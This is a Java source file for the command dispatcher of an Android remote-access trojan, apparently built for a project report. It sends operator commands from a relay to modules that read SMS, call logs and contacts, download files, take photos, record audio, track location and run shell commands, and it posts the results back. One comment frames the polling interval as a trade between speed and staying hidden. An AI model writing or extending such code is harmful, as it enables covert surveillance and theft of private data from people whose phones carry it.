package com.gna.rat;

import android.content.Context;

import org.json.JSONObject;

/**
 * Command dispatcher (report Section 3.7 and Table 3.3).
 *
 * Dispatches on the command type and passes the argument to the module that
 * implements it. Every module returns JSON, which the transport posts to
 * the relay.
 *
 * The set is deliberately small (report Section 3.7): every command has to
 * round-trip through the poll cycle, so a large command surface would
 * multiply the number of paths that need auditing.
 */
public final class Dispatcher {

    private Dispatcher() {
    }

    /**
     * Execute one command.
     *
     * @return the JSON payload to post back to the relay
     */
    public static JSONObject execute(Context ctx, String cmdType, String cmdArg) {
        if (cmdType == null) {
            return err("missing command type");
        }
        try {
            switch (cmdType) {
                case "device_info":
                    return Battery.deviceInfo(ctx);

                case "get_sms":
                    return Providers.getSms(ctx, intArg(cmdArg, 0));

                case "get_calls":
                    return Providers.getCalls(ctx, intArg(cmdArg, 0));

                case "get_contacts":
                    return Providers.getContacts(ctx);

                case "list_files":
                    return FileModule.listFiles(cmdArg);

                case "download_file":
                    return FileModule.downloadFile(ctx, cmdArg);

                case "capture_photo":
                    return CameraModule.capture(ctx, intArg(cmdArg, 0));

                case "record_audio":
                    return MicModule.record(ctx, intArg(cmdArg, 10));

                case "get_location":
                    return LocationModule.getLocation(ctx);

                case "shell":
                    return ShellModule.run(cmdArg);

                case "set_poll":
                    return setPoll(ctx, cmdArg);

                default:
                    return err("unknown command: " + cmdType);
            }
        } catch (Throwable t) {
            return err("module crashed: " + t);
        }
    }

    /**
     * set_poll changes the transport bounds (report Table 3.3).
     *
     * This is the one command that changes the behaviour of the transport
     * layer itself, which is the command an operator uses to trade latency
     * against visibility mid-session.
     */
    private static JSONObject setPoll(Context ctx, String cmdArg) {
        JSONObject out = new JSONObject();
        try {
            int secs = intArg(cmdArg, 0);
            if (secs <= 0) {
                out.put("error", "set_poll needs a positive interval");
                return out;
            }
            int min = Math.max(1, secs);
            int max = Math.max(min, Config.pollMax(ctx));
            Config.setPollBounds(ctx, min, max);
            out.put("poll_interval", min);
            out.put("poll_max", max);
            out.put("note", "interval applied to the transport");
        } catch (Throwable t) {
            out.put("error", String.valueOf(t.getMessage()));
        }
        return out;
    }

    private static int intArg(String arg, int def) {
        if (arg == null || arg.trim().isEmpty()) {
            return def;
        }
        try {
            return Integer.parseInt(arg.trim());
        } catch (NumberFormatException e) {
            return def;
        }
    }

    private static JSONObject err(String message) {
        JSONObject o = new JSONObject();
        try {
            o.put("error", message);
        } catch (Throwable ignored) {
        }
        return o;
    }
}
